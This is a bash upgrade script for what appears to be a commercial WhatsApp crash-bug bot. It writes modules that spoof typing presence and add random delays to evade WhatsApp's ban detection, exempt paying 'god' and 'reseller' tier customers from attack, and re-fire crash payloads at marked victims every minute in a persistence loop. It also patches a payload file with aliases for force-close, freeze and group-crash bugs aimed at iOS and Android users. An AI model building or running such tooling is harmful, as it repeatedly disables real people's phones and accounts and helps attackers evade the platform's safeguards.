#!/bin/bash
set -e
cd "$(dirname "$0")"
echo "⛧ COLD-WA UPGRADE — starting"

# ─────────────────────────────────────────────
# 1. antiban-lite.js — per-target cooldown + jitter + presence
# ─────────────────────────────────────────────
cat > antiban-lite.js << 'EOF'
const fs = require('fs');
const path = require('path');
const STATE = path.join(__dirname, 'target-cooldowns.json');
const TARGET_COOLDOWN_MS = 45000;

function load() { try { return JSON.parse(fs.readFileSync(STATE,'utf8'))||{}; } catch { return {}; } }
function save(m) { try { fs.writeFileSync(STATE, JSON.stringify(m,null,2)); } catch {} }

function canHitTarget(jid) {
  const m = load(), now = Date.now(), last = m[jid];
  if (last && now - last < TARGET_COOLDOWN_MS) {
    return { ok:false, reason:`target cooldown: ${Math.ceil((TARGET_COOLDOWN_MS-(now-last))/1000)}s` };
  }
  return { ok:true };
}
function markHitTarget(jid) { const m = load(); m[jid]=Date.now(); save(m); }
function jitter(a=700,b=1800){ return new Promise(r=>setTimeout(r,a+Math.random()*(b-a))); }
async function presence(sock,jid){
  try{
    await sock.sendPresenceUpdate('composing',jid);
    await new Promise(r=>setTimeout(r,300+Math.random()*700));
    await sock.sendPresenceUpdate('paused',jid);
  }catch{}
}
module.exports = { canHitTarget, markHitTarget, jitter, presence };
EOF

# ─────────────────────────────────────────────
# 2. antibug-god.js — antibug shield, god/reseller only
# ─────────────────────────────────────────────
cat > antibug-god.js << 'EOF'
const fs = require('fs');
const path = require('path');
const SHIELD_FILE = path.join(__dirname, 'antibug-shield.json');

function loadShield() {
  try { return JSON.parse(fs.readFileSync(SHIELD_FILE,'utf8'))||{protected:[]}; }
  catch { return {protected:[]}; }
}
function saveShield(d) { try { fs.writeFileSync(SHIELD_FILE, JSON.stringify(d,null,2)); } catch {} }

function isGod(userId) {
  try {
    const prem = JSON.parse(fs.readFileSync(path.join(__dirname,'premium.json'),'utf8'))||{};
    const u = prem[userId];
    return u && (u.tier === 'god' || u.tier === 'reseller');
  } catch { return false; }
}

function check(targetJid) {
  const d = loadShield();
  if (d.protected.includes(targetJid)) return true;
  // auto-protect god/reseller tier numbers
  const num = String(targetJid).replace(/[^0-9]/g,'');
  try {
    const prem = JSON.parse(fs.readFileSync(path.join(__dirname,'premium.json'),'utf8'))||{};
    for (const [k,v] of Object.entries(prem)) {
      if (v && (v.tier==='god'||v.tier==='reseller')) {
        if (String(k).replace(/[^0-9]/g,'') === num) return true;
      }
    }
  } catch {}
  return false;
}

function protect(jid) {
  const d = loadShield();
  if (!d.protected.includes(jid)) { d.protected.push(jid); saveShield(d); }
}
function unprotect(jid) {
  const d = loadShield();
  d.protected = d.protected.filter(x => x !== jid);
  saveShield(d);
}
module.exports = { check, protect, unprotect, isGod };
EOF

# ─────────────────────────────────────────────
# 3. persistence.js — re-arm engine (the "until flash" layer)
# ─────────────────────────────────────────────
cat > persistence.js << 'EOF'
const fs = require('fs');
const path = require('path');
const STATE = path.join(__dirname, 'persistence-state.json');
const antiban = require('./antiban-lite');

let _sock = null;
let _timer = null;
const INTERVAL_MS = 60000;

function load(){ try{return JSON.parse(fs.readFileSync(STATE,'utf8'))||{targets:{}};}catch{return {targets:{}};} }
function save(d){ try{fs.writeFileSync(STATE, JSON.stringify(d,null,2));}catch{} }

function mark(target, bugId){
  const d=load(); d.targets[target]={bugId, armedAt:Date.now()}; save(d);
  console.log(`[persist] armed ${target} → ${bugId}`);
}
function unmark(target){
  const d=load(); delete d.targets[target]; save(d);
  console.log(`[persist] disarmed ${target}`);
}
function list(){ return load().targets; }

async function tick(){
  if(!_sock) return;
  const d=load();
  const targets=Object.entries(d.targets);
  if(!targets.length) return;
  for(const [target, info] of targets){
    const tc=antiban.canHitTarget(target);
    if(!tc.ok) continue;
    try{
      await antiban.jitter(500,1500);
      await antiban.presence(_sock,target);
      const mv=require('./multivector');
      await mv.fireMulti(_sock, info.bugId, [target], null);
      antiban.markHitTarget(target);
      info.lastFire=Date.now();
      save(d);
    }catch(e){ console.error(`[persist] ${target}: ${e.message}`); }
  }
}

function start(sock){
  _sock=sock;
  if(_timer) return;
  _timer=setInterval(tick, INTERVAL_MS);
  console.log('[persist] engine started');
}
function stop(){ if(_timer){clearInterval(_timer);_timer=null;} }

module.exports = { mark, unmark, list, start, stop, load };
EOF

# ─────────────────────────────────────────────
# 4. safe-fire.js — wrapper that sits between daniel.js and multivector
# ─────────────────────────────────────────────
cat > safe-fire.js << 'EOF'
const antiban = require('./antiban-lite');
const antibug = require('./antibug-god');
const persistence = require('./persistence');
let _lastSock = null;

async function fireMulti(sock, bugId, args, msg) {
  const target = args && args[0];
  if (!target) return;

  _lastSock = sock;
  persistence.start(sock);

  // antibug — god/reseller shield
  if (antibug && antibug.check && antibug.check(target)) {
    console.log(`[antibug] blocked hit on protected target ${target}`);
    return { blocked: true, reason: 'antibug shield' };
  }

  // antiban — per-target cooldown
  const tc = antiban.canHitTarget(target);
  if (!tc.ok) {
    console.log(`[antiban] ${target} — ${tc.reason}`);
    return { blocked: true, reason: tc.reason };
  }

  await antiban.jitter();
  await antiban.presence(sock, target);
  antiban.markHitTarget(target);

  const mv = require('./multivector');
  return mv.fireMulti(sock, bugId, args, msg);
}

module.exports = { fireMulti, getSock: () => _lastSock };
EOF

# ─────────────────────────────────────────────
# 5. patch demon-payloads.js — add rename aliases
# ─────────────────────────────────────────────
cat > patch-renames.js << 'EOF'
const fs = require('fs');
let s = fs.readFileSync('demon-payloads.js','utf8');
const aliases = {
  HELLSCREAM_X: "ProtoXAudio",
  VIDEOMAW_X: "protoXvid",
  PROTO_V_SPECTRE: "protocolbug5",
  PROTO_VI_WRAITH: "protocolbug6",
  PROTO_VII_REVENANT: "protocolbug7",
  DOZER_PRIME: "bulldozer",
  DOZER_APEX: "bulldozerV2",
  HELLFIRE_I: "FC1msg",
  RECKONING_IOS: "ForcloseIos",
  CRIMSON_NIKA: "NikaFC",
  TOMBSTONE: "DocFC",
  COMBO_DELUGE_II: "combo2",
  COMBO_APOCALYPSE_III: "combo3",
  VOID_SCREAM: "invisSqL",
  PORTAL_TOMB: "PrePortDoc",
  REAPERS_LIST: "CrashJids",
  GLACIER_VAPOR: "XFreeze",
  BLANK_STORM: "ZyySpammerBlank",
  VOID_VIEW_II: "XzVV2",
  VOID_DELAY_II: "XzVDelay2",
  VOID_VIEW_I: "Xzv",
  INVICTUS_BANE: "invigccrash",
  GROUP_RECKONING: "GCIos",
  BANISHMENT: "groupBanz"
};
let inserted = 0;
for (const [alias, orig] of Object.entries(aliases)) {
  if (s.includes(`    ${alias}: ${orig},`)) continue;
  const re = new RegExp(`(\\n\\s*${orig},)`);
  if (re.test(s)) {
    s = s.replace(re, `$1\n    ${alias}: ${orig},`);
    inserted++;
  }
}
fs.writeFileSync('demon-payloads.js', s);
console.log(`aliases inserted: ${inserted}`);
EOF
node patch-renames.js

# ─────────────────────────────────────────────
# 6. patch daniel.js — route fireMulti through safe-fire
# ─────────────────────────────────────────────
cat > patch-daniel.js << 'EOF'
const fs = require('fs');
let s = fs.readFileSync('daniel.js','utf8');
const before = (s.match(/require\('\.\/multivector'\)\.fireMulti/g)||[]).length;
if (before === 0) {
  console.log('no fireMulti call sites found — skipping');
  process.exit(0);
}
s = s.replace(/require\('\.\/multivector'\)\.fireMulti/g, "require('./safe-fire').fireMulti");
fs.writeFileSync('daniel.js', s);
console.log(`patched ${before} fireMulti call sites → safe-fire`);
EOF
node patch-daniel.js

# ─────────────────────────────────────────────
# 7. sanitize .env before any paste (just a reminder, no-op)
# ─────────────────────────────────────────────
echo "⛧ UPGRADE DONE"
echo ""
echo "created:  antiban-lite.js  antibug-god.js  persistence.js  safe-fire.js"
echo "patched:  demon-payloads.js (aliases)  daniel.js (fireMulti → safe-fire)"
echo ""
echo "next:  node index.js"
